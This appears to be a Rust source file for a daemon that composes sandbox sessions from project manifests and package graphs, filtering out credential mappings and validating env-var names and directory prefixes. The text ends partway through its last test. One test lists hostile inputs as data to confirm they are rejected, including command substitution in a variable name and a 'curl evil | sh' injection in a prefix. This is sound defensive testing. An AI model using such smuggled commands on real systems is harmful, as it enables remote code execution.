//! Assembles the daemon-side composables for a `CreateSession` request.
//! [`resolve_project_ctx_and_graph`] parses the project `minimal.toml` and resolves its graph,
//! [`build_composables`] derives the project and package composables from that, and
//! [`run_composer`] composes them, mapping every failure to [`InvalidInput`].
//!
//! [`InvalidInput`]: std::io::ErrorKind::InvalidInput

use std::sync::Arc;

// The env-mapping attrs are decoded into `graph`'s typed representation rather than read out of
// `AttrValue` here, so this path and `graph::SetupForPackages` classify an entry through one
// definition.
use boxes::{
    SessionId,
    core::compose::ComposeOptions,
    daemon::composer::{ComposeOutcome, SessionComposer},
    wire::request::{WireBoxEntry, WireContribution},
};
use graph::{EnvFsMapping, EnvMappingClass, EnvMappingKind};
use paths::DaemonAbsPath;

#[derive(Debug)]
struct PackageAttrs {
    state_wiring: Vec<mfile::StateWiring>,
    /// `Dir` for `env_dir_mappings` and `File` for `env_file_mappings`, after the credential
    /// filter.
    fs_mappings: Vec<mfile::PackageFsMapping>,
}

/// Credential-class mappings are dropped (see `TODO(secrets)`) and `read_only` is ignored. An
/// entry that does not decode is an error, not a skip: this extractor feeds a credential filter,
/// so an entry nobody can classify must never reach the session.
fn extract_package_attrs(b: &graph::BuildSpec) -> Result<PackageAttrs, std::io::Error> {
    Ok(PackageAttrs {
        state_wiring: extract_state_wiring(b)?,
        fs_mappings: extract_fs_mappings(b)?,
    })
}

fn extract_state_wiring(b: &graph::BuildSpec) -> Result<Vec<mfile::StateWiring>, std::io::Error> {
    let Some(wiring) = b.attrs.get("env_state_wiring") else {
        return Ok(Vec::new());
    };
    attr_entries(wiring)
        .into_iter()
        .filter_map(|entry| {
            let m = entry.as_map()?;
            let env_var = m.get("env_var")?.as_string()?.clone();
            let prefix = m.get("prefix")?.as_string()?.clone();
            Some(mfile::StateWiring { env_var, prefix })
        })
        .map(|w| {
            // The prefix is joined onto the state dir and sent to the shell helpers, so it has to
            // be one directory name. The task path in `graph::SetupForPackages` applies the same
            // rule (`mfile::is_state_prefix`) and text, also to a spec no Nickel contract has
            // checked.
            if !mfile::is_state_prefix(&w.prefix) {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    mfile::state_prefix_refusal(&b.name, &w.prefix),
                ));
            }
            // A non-identifier name would be evaluated by the helper's `set_env` branch, because
            // bash runs array-subscript arithmetic inside a `declare`d name. The nickel contract
            // rejects such a name at parse time. This re-check covers specs that arrive without
            // it, with the graph's text.
            if !graph::is_valid_env_var_name(&w.env_var) {
                return Err(std::io::Error::new(
                    std::io::ErrorKind::InvalidData,
                    graph::env_var_refusal(&b.name, &w.env_var),
                ));
            }
            Ok(w)
        })
        .collect()
}

fn extract_fs_mappings(
    b: &graph::BuildSpec,
) -> Result<Vec<mfile::PackageFsMapping>, std::io::Error> {
    // TODO(secrets): `class = 'Credential` mappings are filtered out here. When the secrets
    // strategy lands, emit them through a secrets channel instead.
    let mut out = Vec::new();
    for mapping in EnvFsMapping::decode_all(b)? {
        // Trim trailing slashes so `~/.claude/` gives the same mapping as `~/.claude`, and reject
        // an empty path or a bare `/`, so a walker rooted at the filesystem root never reaches the
        // client.
        let path = mapping.path.trim_end_matches('/').to_owned();
        if path.is_empty() {
            tracing::warn!(
                package = %b.name,
                attr = %mapping.kind.attr(),
                "dropping fs mapping with empty or root path; the walker \
                 would otherwise be rooted at the filesystem root",
            );
            continue;
        }
        if mapping.class == EnvMappingClass::Credential {
            tracing::warn!(
                package = %b.name,
                path = %path,
                "dropping Credential-class fs mapping from session composition; \
                 the secrets strategy is deferred, so credentials do not reach the \
                 session sandbox via the composition path",
            );
            continue;
        }
        if mapping.read_only {
            tracing::warn!(
                package = %b.name,
                path = %path,
                "ignoring `read_only = true` on fs mapping; minimal is copy-based \
                 and the resulting sandbox file is writable regardless of the \
                 package author's declared intent",
            );
        }
        out.push(match mapping.kind {
            EnvMappingKind::Dir => mfile::PackageFsMapping::Dir { path },
            EnvMappingKind::File => mfile::PackageFsMapping::File { path },
        });
    }
    Ok(out)
}

/// A single map counts as a list of one.
fn attr_entries(v: &graph::AttrValue) -> Vec<&graph::AttrValue> {
    match v {
        graph::AttrValue::List(l) => l.iter().collect(),
        graph::AttrValue::Map(_) => vec![v],
        _ => Vec::new(),
    }
}

/// [`mctx::Context`] and [`graph::Graph`] are boxed to keep the enum small, since both run to
/// several hundred bytes.
pub(crate) enum ProjectResolution {
    /// No project `minimal.toml` is visible. Project and package contributions are empty.
    NoMFile,
    Full(Box<mctx::Context>, Box<graph::Graph>),
}

/// A missing mfile yields [`ProjectResolution::NoMFile`]. Any other mfile error, and a graph that
/// does not resolve, are returned as `InvalidInput`, so activation fails rather than dropping
/// every package contribution.
#[tracing::instrument(level = "info", name = "compose.resolve_project", skip_all, fields(project_path = %project_path))]
pub(crate) fn resolve_project_ctx_and_graph(
    daemon_ctx: &Arc<mctx::DaemonContext>,
    project_path: &DaemonAbsPath,
) -> Result<ProjectResolution, std::io::Error> {
    // The mfile is read from the daemon's own copy of the workspace, not the client's
    // filesystem, which the daemon may not have. The client's `WorkspaceFilesTarZst` upload fills
    // that copy between `CreateSession` and `ConfigureLoadout`, so this runs after it.
    // `graph_from_all_packages` walks the mfile chain,
    // so the local `packages/*.ncl`, `stacks/*.ncl` and `profiles/*.ncl` must be on disk.
    //
    // The box controls that tree, so the mfile is read beneath it: a `minimal.toml` that links
    // out of the workspace is refused.
    let project_path_std = project_path.as_utf8_path().as_std_path().to_path_buf();
    let mfile = match mctx::MFileSearchStrategy::Within(project_path_std.clone()).find_mfile() {
        Ok(m) => m,
        Err(mctx::Error::MFile(mfile::Error::NotFound)) => {
            tracing::debug!(
                project_path = %project_path,
                "no project mfile at workspace root; project contribution will be empty",
            );
            return Ok(ProjectResolution::NoMFile);
        }
        Err(e) => {
            return Err(std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("loading project mfile at {project_path}: {e}"),
            ));
        }
    };
    let mut ctx = mctx::Context::from_daemon(Arc::clone(daemon_ctx), mfile);
    ctx.confine_mfile_edits_to(project_path_std);
    let graph = {
        let _g = tracing::info_span!("compose.graph_from_all_packages").entered();
        ctx.graph_from_all_packages()
    };
    match graph {
        Ok(graph) => Ok(ProjectResolution::Full(Box::new(ctx), Box::new(graph))),
        Err(e) => Err(std::io::Error::new(
            std::io::ErrorKind::InvalidInput,
            format!("resolving the package graph for {project_path}: {e}"),
        )),
    }
}

/// Fold stack-declared env vars into `session`, dropping any that
/// already have a session-declared entry. Strict-POSIX names land
/// in `vars`, lenient names in `vars_lenient`, anything else is
/// warned and skipped. `stack_name` appears only in that warning.
fn fold_stack_vars_into_session<'a, I>(
    session: &mut mfile::Session,
    stack_name: &str,
    build_env_vars: I,
) where
    I: IntoIterator<Item = (&'a String, &'a mfile::EnvVarValue)>,
{
    for (name, mfile_val) in build_env_vars {
        let value = match mfile_val {
            mfile::EnvVarValue::Value(v) => boxes::core::primitives::VarValue::specified(v.clone()),
            mfile::EnvVarValue::Inherit => boxes::core::primitives::VarValue::Inherit,
        };
        if let Ok(strict) = boxes::core::primitives::StrictVarName::try_new(name.clone()) {
            session.vars.entry(strict).or_insert(value);
        } else if let Ok(entry) =
            boxes::core::primitives::LenientVarEntry::try_new(name.as_str(), value)
        {
            let already_present = session
                .vars_lenient
                .iter()
                .any(|existing| existing.name() == entry.name());
            if !already_present {
                session.vars_lenient.push(entry);
            }
        } else {
            tracing::warn!(
                stack = %stack_name,
                var = %name,
                "skipping stack build_env_var: name is neither strict nor lenient POSIX-shaped",
            );
        }
    }
}

/// The [`mfile::ProjectComposable`] unions `[session]`, `[stack]` additions and the graph-level
/// [`graph::Stack`]'s own packages and env vars. Session-declared entries win on conflict.
/// Graph-stack material needs [`ProjectResolution::Full`].
///
/// There is one [`mfile::PackageComposable`] per package in the transitive runtime closure of the
/// client's requested packages and the project packages that contributes at least one
/// `env_state_wiring` or fs-mapping entry.
pub(crate) fn build_composables(
    project_path: &DaemonAbsPath,
    declared_path: &paths::HostAbsPath,
    resolution: &ProjectResolution,
    contribution: &WireContribution,
    hooks_enabled: bool,
) -> Result<
    (
        Option<mfile::ProjectComposable>,
        Vec<mfile::PackageComposable>,
    ),
    std::io::Error,
> {
    let (ctx, graph) = match resolution {
        ProjectResolution::NoMFile => return Ok((None, Vec::new())),
        ProjectResolution::Full(ctx, graph) => (ctx.as_ref(), graph.as_ref()),
    };
    let mfile = ctx.minimal_file();

    let graph_stack = mfile.stack.as_ref().and_then(|s| graph.stack(&s.name));

    // The packages this project puts in every session: `[session] packages`, `[stack]`
    // build and runtime packages, and the graph-level `Stack`'s lists. They feed `top_level_names`
    // for the closure walk and the effective Session block, so they land in the sandbox.
    //
    // When the client sent the box's expanded entry, the entry is the only source of the
    // project's `[session]` items. The client already expanded a `[session]` table into a session
    // entry, and a task entry must not inherit it. So `[session]` is not read here, and the
    // entry's own packages join the closure walk below.
    let entry = contribution.entry.as_deref();
    let session_table = if entry.is_some() {
        None
    } else {
        mfile.session.as_ref()
    };
    let project_declared_packages: std::collections::BTreeSet<String> = {
        let mut all = std::collections::BTreeSet::<String>::new();
        if let Some(s) = session_table {
            all.extend(s.packages.iter().cloned());
        }
        if let Some(stack) = mfile.stack.as_ref() {
            all.extend(stack.build_packages.iter().cloned());
            all.extend(stack.runtime_packages.iter().cloned());
        }
        if let Some(gstack) = graph_stack {
            all.extend(gstack.build_packages.iter().cloned());
            all.extend(gstack.runtime_packages.iter().cloned());
        }
        all
    };

    let top_level_names: Vec<String> = {
        let mut set = project_declared_packages.clone();
        set.extend(
            contribution
                .requested_packages
                .iter()
                .map(|p| p.name.clone()),
        );
        // An entry package gets its `env_state_wiring` and fs mappings,
        // the same as a `[session]` package. The composer adds the
        // package itself to the box when it reads the entry.
        if let Some(packages) = entry.and_then(|e| e.packages.as_ref()) {
            set.extend(packages.iter().cloned());
        }
        set.into_iter().collect()
    };

    // Nothing contributes without project packages, an on-disk `[session]` block or graph-stack
    // `build_env_vars`. Checking first skips the `mfile.session.clone()` allocation on the
    // bare-mfile path.
    let has_material = !project_declared_packages.is_empty()
        || session_table.is_some_and(|s| !s.is_empty())
        || graph_stack.is_some_and(|g| !g.build_env_vars.is_empty());
    let project_composable = if !has_material {
        None
    } else {
        let mut effective = session_table.cloned().unwrap_or_default();
        effective.packages = project_declared_packages.into_iter().collect();
        if let Some(gstack) = graph_stack {
            fold_stack_vars_into_session(&mut effective, &gstack.name, &gstack.build_env_vars);
        }
        // `--no-hooks` drops the project's transition scripts before they reach the composer.
        // Clearing them ahead of the recheck below makes a `[session]` block whose only material
        // was hooks yield no composable rather than an empty one.
        if !hooks_enabled {
            effective.lifecycle_hooks.clear();
        }
        // Every stack var could fail both strict and lenient validation, leaving `effective`
        // empty despite the check above.
        (!effective.is_empty()).then(|| {
            // The declared path, not the workspace this mfile was read from. The workspace is
            // per-session (`.../sessions/<id>/tree`), so stamping it would give the same project
            // a different identity on every activation, which the hooks policy matches against
            // and every error message quotes back at the user.
            mfile::ProjectComposable::new(declared_path.clone().into(), effective)
        })
    };

    tracing::info!(
        project_path = %project_path,
        top_level_names = ?top_level_names,
        entry = ?entry.map(|e| e.name.as_str()),
        reads_session_table = session_table.is_some(),
        "compose: walking top-level packages for env_state_wiring + \
         env_dir/file_mappings",
    );
    // Resolve each name individually rather than through `top_level_names.as_bsrs(graph)`, which
    // short-circuits on the first unknown name. One project-declared package the graph does not
    // know, such as one in an upstream not fetched yet, would then drop every other package's
    // contribution too.
    let (resolved, unresolved): (Vec<_>, Vec<_>) = top_level_names
        .iter()
        .map(|n| (n, graph.by_name(n).copied()))
        .partition(|(_, bsr)| bsr.is_some());
    if !unresolved.is_empty() {
        let names: Vec<&str> = unresolved.iter().map(|(n, _)| n.as_str()).collect();
        tracing::warn!(
            project_path = %project_path,
            unresolved = ?names,
            "some declared packages are not present in the graph and will \
             contribute nothing (no env_state_wiring, no env_dir/file_mappings); \
             remaining top-level packages continue to be walked",
        );
    }
    let top_levels: Vec<graph::BuildSpecRef> =
        resolved.into_iter().filter_map(|(_, bsr)| bsr).collect();
    let mut package_composables = Vec::new();
    for bsr in graph::Transitives::for_toplevels(graph, top_levels, false).keys() {
        let Some(bs) = graph.get(bsr) else { continue };
        let PackageAttrs {
            state_wiring,
            fs_mappings,
        } = extract_package_attrs(bs)?;
        if state_wiring.is_empty() && fs_mappings.is_empty() {
            // Most packages have neither, so this logs at trace to keep a walk over a big
            // closure from flooding the log.
            tracing::trace!(
                project_path = %project_path,
                package = %bs.name,
                "compose: package has no env_state_wiring or fs mappings; skipping",
            );
            continue;
        }
        tracing::info!(
            project_path = %project_path,
            package = %bs.name,
            state_wiring_len = state_wiring.len(),
            fs_mappings = ?fs_mappings,
            "compose: package contributes vars and/or patches",
        );
        package_composables.push(mfile::PackageComposable::new(
            bs.name.clone(),
            state_wiring,
            fs_mappings,
        ));
    }
    Ok((project_composable, package_composables))
}

#[derive(Debug)]
pub(crate) struct ComposedGraph {
    pub(crate) names: std::collections::HashSet<String>,
    pub(crate) pin: Option<crate::env::UpstreamPin>,
}

/// Synchronous and expensive (nickel evaluation, graph resolution), so callers on an async
/// runtime should wrap it in a blocking-safe helper. It has no `.await`, so its non-`Send`
/// intermediaries ([`mctx::Context`], nickel-`Rc`-carrying errors) never cross one.
///
/// `project_path` is where the mfile is read from, the session's daemon-side workspace.
/// `declared_path` is where the project lives on the user's machine, from the session record, and
/// only it is a stable identity for the project (see [`build_composables`]).
///
/// Also returns the package names and `[upstream]` pin of the compose-time graph, `None` when the
/// workspace had no mfile. The finalize-time package check answers from them instead of
/// evaluating the graph a second time.
pub(crate) fn run_compose(
    daemon_ctx: &Arc<mctx::DaemonContext>,
    project_path: &DaemonAbsPath,
    declared_path: &paths::HostAbsPath,
    contribution: WireContribution,
    hooks_enabled: bool,
) -> Result<(ComposeOutcome, Option<ComposedGraph>), std::io::Error> {
    let resolution = resolve_project_ctx_and_graph(daemon_ctx, project_path)?;
    let graph_names = match &resolution {
        ProjectResolution::NoMFile => None,
        ProjectResolution::Full(ctx, graph) => Some(ComposedGraph {
            names: graph.names().map(str::to_owned).collect(),
            pin: crate::env::UpstreamPin::of(ctx.minimal_file()),
        }),
    };
    let (project_composable, package_composables) = build_composables(
        project_path,
        declared_path,
        &resolution,
        &contribution,
        hooks_enabled,
    )?;
    let mut contribution = contribution;
    if hooks_enabled && let Some(spec) = stored_spec_beside(project_path)? {
        compose_hooks_from_stored_spec(&mut contribution, declared_path, &spec);
    }
    let outcome = run_composer(contribution, project_composable, package_composables)?;
    Ok((outcome, graph_names))
}

pub(crate) struct StoredHooks {
    entry: String,
    box_type: String,
    hooks: Vec<mfile::spec::SpecHook>,
}

/// The hooks of the spec stored beside the box's workspace, `project_path`: the
/// [`boxes::store::SPEC_FILE`] in the workspace's parent, the box's own directory. `None` when the
/// box stores no spec, or a spec with no `lifecycle_hooks` key.
///
/// It reads only `v`, `entry`, `box.type` and `lifecycle_hooks`. A stored spec also carries keys
/// that other readers read one at a time, such as `io.exec_enabled`, `[[file_exports]]` and
/// `network.vpn_network_names`, and a whole-spec parse refuses them.
///
/// # Errors
///
/// A stored spec that exists but cannot be read fails the compose, so the
/// box never runs hooks from a source other than its stored spec. A stored
/// spec that is not JSON fails the compose with `InvalidInput`. So does a
/// hook list in a spec that is not a v0 Box Spec, that names no `entry` or
/// `box.type`, or that has a hook with no valid `declared_by`.
fn stored_spec_beside(project_path: &DaemonAbsPath) -> Result<Option<StoredHooks>, std::io::Error> {
    let Some(dir) = project_path.as_utf8_path().parent() else {
        return Ok(None);
    };
    let path = dir.join(boxes::store::SPEC_FILE);
    let bytes = match std::fs::read(&path) {
        Ok(bytes) => bytes,
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => return Ok(None),
        Err(e) => {
            tracing::error!(spec_path = %path, error = %e, "could not read the stored box spec");
            return Err(std::io::Error::new(
                e.kind(),
                format!("reading the stored box spec at {path}: {e}"),
            ));
        }
    };
    stored_hooks(&bytes).inspect_err(|e| {
        tracing::error!(spec_path = %path, error = %e, "the stored box spec is refused");
    })
}

fn stored_hooks(bytes: &[u8]) -> Result<Option<StoredHooks>, std::io::Error> {
    let refused = |why: String| std::io::Error::new(std::io::ErrorKind::InvalidInput, why);
    let spec: serde_json_lenient::Value = serde_json_lenient::from_slice(bytes)
        .map_err(|e| refused(format!("the stored box spec is not JSON: {e}")))?;
    let Some(hooks) = spec.get("lifecycle_hooks") else {
        return Ok(None);
    };
    let version = spec.get("v").and_then(serde_json_lenient::Value::as_u64);
    if version != Some(u64::from(mfile::spec::BOX_SPEC_VERSION)) {
        return Err(refused(format!(
            "the stored box spec has lifecycle_hooks, and its version is not {}",
            mfile::spec::BOX_SPEC_VERSION
        )));
    }
    let text = |value: Option<&serde_json_lenient::Value>, key: &str| {
        value
            .and_then(serde_json_lenient::Value::as_str)
            .map(str::to_owned)
            .ok_or_else(|| {
                refused(format!(
                    "the stored box spec has lifecycle_hooks and no {key}"
                ))
            })
    };
    let entry = text(spec.get("entry"), "entry")?;
    let box_type = text(spec.get("box").and_then(|b| b.get("type")), "box.type")?;
    let hooks: Vec<mfile::spec::SpecHook> = serde_json_lenient::from_value(hooks.clone())
        .map_err(|e| refused(format!("the stored box spec's lifecycle_hooks: {e}")))?;
    Ok(Some(StoredHooks {
        entry,
        box_type,
        hooks,
    }))
}

/// The hooks of `stored` whose `declared_by` names the project replace every project hook, both
/// the ones read from `[session]` and the ones the expanded entry sent. A loadout's hooks stay on
/// the client's contribution, so the stored loadout hooks are not added a second time.
pub(crate) fn compose_hooks_from_stored_spec(
    contribution: &mut WireContribution,
    declared_path: &paths::HostAbsPath,
    stored: &StoredHooks,
) {
    let project: Vec<_> = stored
        .hooks
        .iter()
        .filter(|h| h.declared_by == mfile::spec::HookDeclarer::Project)
        .map(|h| h.hook.clone())
        .collect();
    tracing::info!(
        entry = %stored.entry,
        stored_hooks = stored.hooks.len(),
        project_hooks = project.len(),
        "compose: the project's lifecycle hooks come from the stored spec"
    );
    let entry = contribution.entry.get_or_insert_with(|| {
        Box::new(WireBoxEntry::new(
            &stored.entry,
            &stored.box_type,
            declared_path.clone().into(),
        ))
    });
    entry.lifecycle_hooks = Some(project);
}

/// Every error is mapped to [`std::io::ErrorKind::InvalidInput`] with a contextualized message,
/// so the async handler can propagate it verbatim.
pub(crate) fn run_composer(
    contribution: WireContribution,
    project_composable: Option<mfile::ProjectComposable>,
    package_composables: Vec<mfile::PackageComposable>,
) -> Result<ComposeOutcome, std::io::Error> {
    let mut composer = SessionComposer::new(contribution);
    if let Some(pc) = project_composable {
        composer.add(pc).map_err(|e| {
            std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("project contribution failed: {e}"),
            )
        })?;
    }
    for pc in package_composables {
        let name = pc.package_name().to_string();
        composer.add(pc).map_err(|e| {
            std::io::Error::new(
                std::io::ErrorKind::InvalidInput,
                format!("package `{name}` contribution failed: {e}"),
            )
        })?;
    }
    composer
        .compose(SessionId::nil(), ComposeOptions::default())
        .map_err(|e| std::io::Error::new(std::io::ErrorKind::InvalidInput, e.to_string()))
}

#[cfg(test)]
mod tests {
    use super::*;
    use boxes::core::compose::Composable;
    use decode::Layer;
    use indoc::indoc;

    #[test]
    fn state_wiring_composition_matches_setup_for_packages() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"go\",
                    build_deps = [],
                    cmd = \"\",
                    attrs.env_state_wiring = [
                      { env_var = \"GOCACHE\", prefix = \"gocache\" },
                      { env_var = \"GOMODCACHE\", prefix = \"gomodcache\" },
                    ],
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bsr = g.by_name("go").unwrap();
        let bs = g.get(bsr).unwrap();

        let legacy = graph::SetupForPackages::build(&g, [bsr]).unwrap();

        let PackageAttrs {
            state_wiring,
            fs_mappings,
        } = extract_package_attrs(bs).unwrap();
        assert!(fs_mappings.is_empty(), "no fs mappings on this fixture");
        let composable = mfile::PackageComposable::new("go", state_wiring, fs_mappings);
        let env = |_: &str| Err(std::env::VarError::NotPresent);
        let contribution = composable.contribute(&env).unwrap();

        let composition_env_vars: std::collections::BTreeMap<String, String> = contribution
            .vars()
            .iter()
            .map(|pv| (pv.var().name().to_string(), pv.var().value().to_string()))
            .collect();
        assert_eq!(composition_env_vars, legacy.env_vars);

        let composition_state_dirs: std::collections::BTreeSet<String> = composition_env_vars
            .values()
            .filter_map(|v| v.strip_prefix("/state/"))
            .filter(|p| !p.is_empty() && !p.contains('/'))
            .map(str::to_owned)
            .collect();
        assert_eq!(composition_state_dirs, legacy.state_dirs);
    }

    #[test]
    fn credential_class_fs_mappings_are_filtered_out() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"claude-code\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_dir_mappings = [{ read_only = false, path = \"~/.claude\", class = 'State }],
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\", class = 'Credential }],
                    },
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("claude-code").unwrap()).unwrap();

        let PackageAttrs { fs_mappings, .. } = extract_package_attrs(bs).unwrap();
        assert_eq!(
            fs_mappings,
            vec![mfile::PackageFsMapping::Dir {
                path: "~/.claude".to_string(),
            }],
        );
    }

    #[test]
    fn an_unclassifiable_fs_mapping_fails_extraction() {
        let layer = Layer::new_for_test(
            indoc! {
                "
                let {BuildSpec, ..} = import \"minimal.ncl\" in
                {
                    name = \"claude-code\",
                    build_deps = [],
                    cmd = \"\",
                    attrs = {
                        env_file_mappings = [{ read_only = false, path = \"~/.claude.json\" }],
                    },
                } | BuildSpec
                "
            }
            .to_string(),
        )
        .unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("spec parsing failed");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("claude-code").unwrap()).unwrap();

        let err = extract_package_attrs(bs)
            .expect_err("an entry with no class must not reach the composer");
        assert_eq!(err.kind(), std::io::ErrorKind::InvalidData);
        assert!(
            err.to_string().contains("claude-code") && err.to_string().contains("class"),
            "the error must name the package and the offending field, got {err}"
        );
    }

    #[test]
    fn fold_stack_vars_splits_by_name_shape() {
        let mut session = mfile::Session::default();
        let vars = [
            (
                "RUST_LOG".to_string(),
                mfile::EnvVarValue::Value("info".into()),
            ),
            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
            (
                "a=bad=name".to_string(),
                mfile::EnvVarValue::Value("x".into()),
            ),
        ];
        fold_stack_vars_into_session(&mut session, "test-stack", vars.iter().map(|(k, v)| (k, v)));

        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        assert!(
            session.vars.contains_key(&strict_name),
            "strict-shaped went to vars"
        );
        assert_eq!(
            session.vars_lenient.len(),
            1,
            "lenient-shaped went to vars_lenient"
        );
        assert_eq!(session.vars_lenient[0].name().as_ref(), "some-dashed-name",);
    }

    #[test]
    fn fold_stack_vars_never_overrides_session_declared() {
        let strict_name = boxes::core::primitives::StrictVarName::try_new("RUST_LOG").unwrap();
        let mut session = mfile::Session::default();
        session.vars.insert(
            strict_name.clone(),
            boxes::core::primitives::VarValue::specified("debug"),
        );
        let lenient_entry = boxes::core::primitives::LenientVarEntry::try_new(
            "some-dashed-name",
            boxes::core::primitives::VarValue::specified("session-wins"),
        )
        .unwrap();
        session.vars_lenient.push(lenient_entry);

        let stack_vars = [
            (
                "RUST_LOG".to_string(),
                mfile::EnvVarValue::Value("info".into()),
            ),
            (
                "some-dashed-name".to_string(),
                mfile::EnvVarValue::Value("stack-loses".into()),
            ),
        ];
        fold_stack_vars_into_session(
            &mut session,
            "test-stack",
            stack_vars.iter().map(|(k, v)| (k, v)),
        );

        match session.vars.get(&strict_name).unwrap() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "debug", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
        assert_eq!(session.vars_lenient.len(), 1);
        match session.vars_lenient[0].value() {
            boxes::core::primitives::VarValue::Specified { value } => {
                assert_eq!(value, "session-wins", "session-declared value survives");
            }
            other => panic!("expected Specified, got {other:?}"),
        }
    }

    /// The `attrs` contract of `BuildSpec` refuses a multi-component prefix when the spec loads.
    /// The same spec with a one-name prefix loads first, so a load error for another reason
    /// cannot pass for the refusal.
    #[test]
    fn multi_component_state_wiring_prefix_errors() {
        let spec = |prefix: &str| {
            format!(
                "let {{BuildSpec, ..}} = import \"minimal.ncl\" in\n\
                 {{ name = \"bad\", build_deps = [], cmd = \"\", \
                 attrs.env_state_wiring = [{{ env_var = \"WEIRD\", prefix = \"{prefix}\" }}] }} \
                 | BuildSpec\n"
            )
        };

        let layer = Layer::new_for_test(spec("artifacts")).unwrap_or_else(|e| {
            e.report_to_stderr();
            panic!("the one-name prefix did not load, so the test proves nothing");
        });
        let g = graph::Graph::new().ingest(layer).unwrap();
        let bs = g.get(g.by_name("bad").unwrap()).unwrap();
        assert_eq!(extract_package_attrs(bs).unwrap().state_wiring.len(), 1);

        match Layer::new_for_test(spec("cache/artifacts")) {
            Ok(_) => panic!("a multi-component prefix loaded"),
            Err(decode::Error::Nickel(_)) => {}
            Err(e) => {
                e.report_to_stderr();
                panic!("the prefix was refused by the reader, not the contract");
            }
        }
    }

    /// The spec is built by hand, so these cases reach the check whatever the contract does.
    #[test]
    fn a_wiring_entry_the_contract_never_saw_is_refused_at_composition() {
        let spec = |env_var: &str, prefix: &str| {
            let mut entry = decode::AttrValue::Map(Default::default());
            if let decode::AttrValue::Map(m) = &mut entry {
                m.insert(
                    "env_var".to_string(),
                    decode::AttrValue::String(env_var.to_string(), None),
                );
                m.insert(
                    "prefix".to_string(),
                    decode::AttrValue::String(prefix.to_string(), None),
                );
            }
            // `BuildSpec` has a private field, so it is built from its default
            let mut b = graph::BuildSpec::default();
            b.attrs.insert("env_state_wiring".to_string(), entry);
            b.name = "bad".into();
            b
        };

        for (env_var, prefix, quoted) in [
            (
                "X[$(touch /tmp/pwned)]",
                "gocache",
                "\"X[$(touch /tmp/pwned)]\"",
            ),
            ("1A", "gocache", "\"1A\""),
            ("A\nB", "gocache", "\"A\\nB\""),
            ("GOCACHE", "..", "\"..\""),
            ("GOCACHE", "cache/artifacts", "\"cache/artifacts\""),
            ("GOCACHE", "cache:artifacts", "\"cache:artifacts\""),
            ("GOCACHE", "x; curl evil | sh", "\"x; curl evil | sh\""),
            ("GOCACHE", "a\u{1b}[2Jb", "\"a\\u{1b}[2Jb\""),
        ] {
            let b = spec(env_var, prefix);
            let err = extract_package_attrs(&b).expect_err(quoted);
            assert_eq!(err.kind(), std::io::ErrorKind::InvalidData, "{quoted}");
            let msg = err.to_string();
            assert!(msg.contains("`bad`"), "names the package: {msg}");
            assert!(msg.contains(quoted), "quotes {quoted} escaped: {msg}");
            assert!(!msg.contains(['\n', '\u{1b}']), "one line: {msg:?}");
            let graph_text = if graph::is_valid_env_var_name(env_var) {
                mfile::state_prefix_refusal("bad", prefix)
            } else {
                graph::env_var_refusal("bad", env_var)
            };
            assert_eq!(msg, graph_text, "the graph's text");
        }

        let ok = extract_package_attrs(&spec("GOCACHE", "gocache")).expect("a plain entry");
        assert_eq!(ok.state_wiring.len(), 1);
    }

    #[tokio::test(flavor = "multi_thread", worker_threads = 2)]
    async fn entry_only_package_contributes_its_state_wiring() {
        let project = tempfile::TempDir::new().unwrap();
        std::fs::write(
            project.path().join(mfile::MFILE_NAME),
            "[defaults.session]\npackages = [\"cargo\"]\n",
        )
        .unwrap();
        let pkg_dir = project.path().join("packages").join("wired");
        std::fs::create_dir_all(&pkg_dir).unwrap();
        std::fs::write(
            pkg_dir.join("build.ncl"),
            indoc! {"
                let {build, ..} = import \"minimal.ncl\" in
                build {
                    name = \"wired\",
                    build_deps = [],
                    cmd = \"\",
                    attrs.env_state_wiring = [
                      { env_var = \"WIRED_CACHE\", prefix = \"wired\" },
                    ],
                }
            "},
        )
        .unwrap();

        let cache = tempfile::TempDir::new().unwrap();
        let state = tempfile::TempDir::new().unwrap();
        let mctx_config = mctx::ConfigBuilder::new()
            .with_cache_dir(cache.path())
            .with_state_dir(state.path())
            .with_daemon_id("test".to_string())
            .build()
            .unwrap();
        let daemon = Arc::new(mctx::DaemonContext::init(mctx_config).unwrap());
        let path = DaemonAbsPath::try_new(project.path().to_str().unwrap()).unwrap();
        let declared = paths::HostAbsPath::try_new("/home/dev/myproject").unwrap();
        let resolution = resolve_project_ctx_and_graph(&daemon, &path)
            .expect("a project with one local package resolves offline");

        let mut entry =
            boxes::wire::request::WireBoxEntry::new("check", "task", declared.clone().into());
        entry.packages = Some(vec!["wired".into()]);
        let contribution = WireContribution {
            entry: Some(Box::new(entry)),
            ..WireContribution::default()
        };
        let (project_composable, packages) =
            build_composables(&path, &declared, &resolution, &contribution, true).unwrap();

        assert!(
            project_composable.is_none(),
            "with an entry, the `[session]` table contributes nothing",
        );
        let names: Vec<&str> = packages.iter().map(|p| p.package_name()).collect();
        assert_eq!(names, ["wired"], "the entry package is walked");
        let env = |_: &str| Err(std::env::VarError::NotPresent);
        let wired = packages
            .into_iter()
            .next()
            .unwrap()
            .contribute(&env)
            .unwrap();
        let vars: Vec<(&str, &str)> = wired
            .vars()
            .iter()
